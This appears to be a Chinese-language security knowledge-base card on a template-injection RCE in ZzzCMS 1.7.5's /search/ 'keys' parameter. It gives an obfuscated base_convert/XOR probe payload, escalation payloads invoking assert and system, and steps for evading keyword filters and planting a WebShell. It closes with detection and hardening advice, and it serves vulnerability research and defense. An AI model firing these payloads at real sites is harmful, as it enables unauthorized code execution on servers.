---
id: web-php-rce-zzzcms-search-keys-array-map-template-probe
title: ZzzCMS 1.7.5 前台 search keys 模板注入：{if:array_map(...)}{endif} 调用任意函数并以 yizogi Cookie 回显探测
type: scenario
domain: web
path: web/php/rce
technique: zzzcms-search-keys-array-map-template-probe
aliases:
- ZzzCMS 1.7.5 前台 RCE
- ZzzCMS search keys 注入
- array_map setcookie 探测
- yizogi Cookie
- base_convert XOR 混淆 payload
- ZzzCMS 模板标签 array_map
tags:
- php
- zzzcms
- cms
- template-injection
- rce
- array-map
- base-convert
- waf-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: ZzzCMS 1.7.5
verification:
  verified_by: verifier-V830
  verified_at: '2026-11-15T21:22:23+08:00'
  notes: 已对照原文全文与5张图核对：日志中的 /search/?keys={if:array_map(base_convert(31298929054286,10,32),array((base_convert(10,10,36)^base_convert(25,10,36)^base_convert(3,10,36)).yizogi.(...)))}{endif} 与卡片一致；已复算 base_convert(31298929054286,10,32)='setcookie'、a^p^3='"'，等价 array_map('setcookie', array('yizogi'))，yizogi Cookie 探测描述与原文相符；原文明确写'zzzcms 1.7.5 的前台rce漏洞'，affected_versions='ZzzCMS 1.7.5' 设置正确。文章仅验证到探测、完整利用引用他文，卡片已注明边界，合理。未验证点：未在 ZzzCMS 1.7.5 环境复现、未验证各版本受影响范围（原文只提 1.7.5）；frontmatter 无 sources/source_url。--force dedup_review 成立：与后台模板 assert 卡（1.61）入口/版本/PoC 不同，与 seacms 卡 CMS 不同；dedup 重跑 rec new。图片1/2/3/4/5 与后门、bypass_disablefunc、日志与 IP 溯源内容一致。
---

## 一句话结论

ZzzCMS 1.7.5 前台 `/search/` 的 `keys` 参数会进入模板表达式解析，`{if:表达式}{endif}` 中的函数被原样执行；文章中的探测 payload 用 `base_convert` 与 XOR 混淆构造出 `array_map('setcookie', array('yizogi'))`，命中后响应会设置 `yizogi` Cookie，证明模板表达式可调用任意 PHP 函数；把回调换成 `assert`/`system`/`passthru` 等即可进一步执行代码或命令。

## 原理

- **模板标签直接求值**：ZzzCMS 自研模板把 `{if:表达式}...{endif}` 编译为 PHP 的 `if(表达式){...}`，表达式部分没有函数白名单；`keys` 等前台参数被拼进模板后，表达式在渲染阶段执行。
- **array_map 是任意函数调用器**：`array_map($callback, array($arg))` 会对数组元素调用 `$callback`，因此只要能把 `$callback` 和 `$arg` 送进表达式，就能调用任意 PHP 函数（受 `disable_functions` 限制）。
- **payload 的混淆构造**：`base_convert(31298929054286,10,32)` 的结果是字符串 `setcookie`；`base_convert(10,10,36)`、`base_convert(25,10,36)`、`base_convert(3,10,36)` 分别是 `a`、`p`、`3`，三者 ASCII 异或得到双引号 `"`；再与 `yizogi` 拼接，最终表达式等价于 `array_map("setcookie", array("yizogi"))`。
- **为什么用 setcookie 做探测**：`setcookie` 无回显但会在响应头写入 `Set-Cookie: yizogi=...`，攻击者只需看响应头即可判断表达式是否执行；这比 `phpinfo()` 更隐蔽，也不依赖页面回显位置。
- **为什么能升级为 RCE**：模板表达式可调用任意函数，`assert`（PHP 7 字符串求值）或 `system`/`passthru` 等命令函数未被禁用时，把 `array_map` 的回调与参数换成执行函数即可；文章将其判定为 ZzzCMS 1.7.5 前台 RCE，并引用公开分析给出完整利用。
- **WAF 视角**：payload 里没有 `setcookie`、`assert`、`system` 等明文关键字，只有 `base_convert`、数字与 XOR 运算；按关键字匹配的 WAF/日志规则容易漏掉。

## 触发条件

- 目标为 ZzzCMS 1.7.5（文章明确指出的前台 RCE 版本），`/search/` 路由可访问。
- `keys` 参数进入模板解析/编译，`{if:...}{endif}` 标签未禁用。
- PHP 未禁用 `array_map` 及目标回调函数（`setcookie` 用于探测；RCE 需 `assert`/`system` 等可用）。
- 目标未对模板输入做语义级白名单（仅关键字黑名单时可被 base_convert/XOR 绕过）。
- 已获得授权；探测 Cookie 与后续命令执行仅限授权目标。

## 利用步骤

1. **确认模板求值**：访问 `/search/?keys={if:1+1}{endif}` 或类似表达式，观察页面/响应是否变化。
2. **发送探测 payload**：把文章中的 `keys` 值 URL 解码后提交；若响应头出现 `Set-Cookie: yizogi=...`，说明 `array_map('setcookie', ['yizogi'])` 已执行，模板注入成立。
3. **替换回调**：在 PHP 7 环境把回调换成 `assert`、参数换成 `phpinfo();`/`system('id');` 等；若 `assert` 不可用，换 `system`/`passthru`/`shell_exec` 或写文件函数。
4. **绕过关键字过滤**：继续用 `base_convert`、XOR、字符串拼接、`chr()` 等方式隐藏函数名与命令；参考同 CMS 后台模板标签卡与海洋 CMS 搜索模板卡的绕过手法。
5. **验证与收尾**：读取命令输出或写 WebShell；记录请求与响应；测试后通知升级/修复模板解析。

## PoC

```text
# 文章日志中的探测 payload（URL 解码后）
/search/?keys={if:array_map(base_convert(31298929054286,10,32),array((base_convert(10,10,36)^base_convert(25,10,36)^base_convert(3,10,36)).yizogi.(base_convert(10,10,36)^base_convert(25,10,36)^base_convert(3,10,36))))}{endif}

# 等价明文（仅用于理解，实际利用会被关键字规则拦截）
/search/?keys={if:array_map("setcookie",array("yizogi"))}{endif}

# 命中特征：响应头出现 Set-Cookie: yizogi=...
```

```text
# 升级思路（PHP 7 assert 字符串求值可用时；需目标实际允许）
/search/?keys={if:array_map("assert",array("phpinfo();"))}{endif}
# 或命令函数未被禁用时
/search/?keys={if:array_map("system",array("id"))}{endif}
```

## 变体与关联

- **同 CMS 后台模板 getshell**：后台模板编辑写 `{if:assert($_POST[x])}` 的链见 [[web-php-rce-zzzcms-admin-template-assert-webshell]]；本卡是前台 `keys` 参数进入模板、用 `array_map` 调用任意函数，入口与版本不同，属 append 场景。
- **海洋 CMS 搜索模板代码执行**：`search.php` 的 `{searchpage:...}` 标签与大小写函数名绕过见 [[web-php-rce-seacms-search-template-code-execution]]；模板标签求值家族相同，CMS 与参数不同。
- **苹果 CMS `{if-...}` 注入**：见 [[web-generic-ssti-maccms-ifex-template-tag-eval-injection]]。
- **PHP 回调 sink 家族**：`array_map(assert, ...)`、`array_uintersect_uassoc` 等冷门回调见 [[web-php-rce-class-array-map-assert-webshell]] 与 [[web-php-rce-webshell-obscure-callback-uintersect]]。
- **边界**：PHP 8 下 `assert(string)` 不再执行；`disable_functions` 禁用 `array_map` 或全部命令函数时需换 sink；文章只验证到 `setcookie` 探测，完整 RCE 需按目标环境选择回调并自测。

## 检测与防御

- **修复**：升级 ZzzCMS 到修复版本；不要将用户输入作为模板表达式渲染，对 `keys` 等参数做白名单/转义。
- **WAF/检测**：对模板输入做语义归一化，识别 `base_convert`、XOR、`array_map`、`{if:` 等组合；监控 `/search/?keys=` 中出现模板标签、base_convert 长数字与异常 `Set-Cookie`（如 `yizogi`）。
- **加固**：禁用不必要的危险函数（`assert`、`system`、`passthru` 等），启用 `disable_functions`；模板目录与缓存目录最小权限；对前台搜索参数做类型与长度限制。
- **应急**：发现 `yizogi` 类探测 Cookie 或模板标签请求后，检查同一来源后续请求、Web 目录新增文件与命令执行痕迹，轮换凭据并修复模板解析。
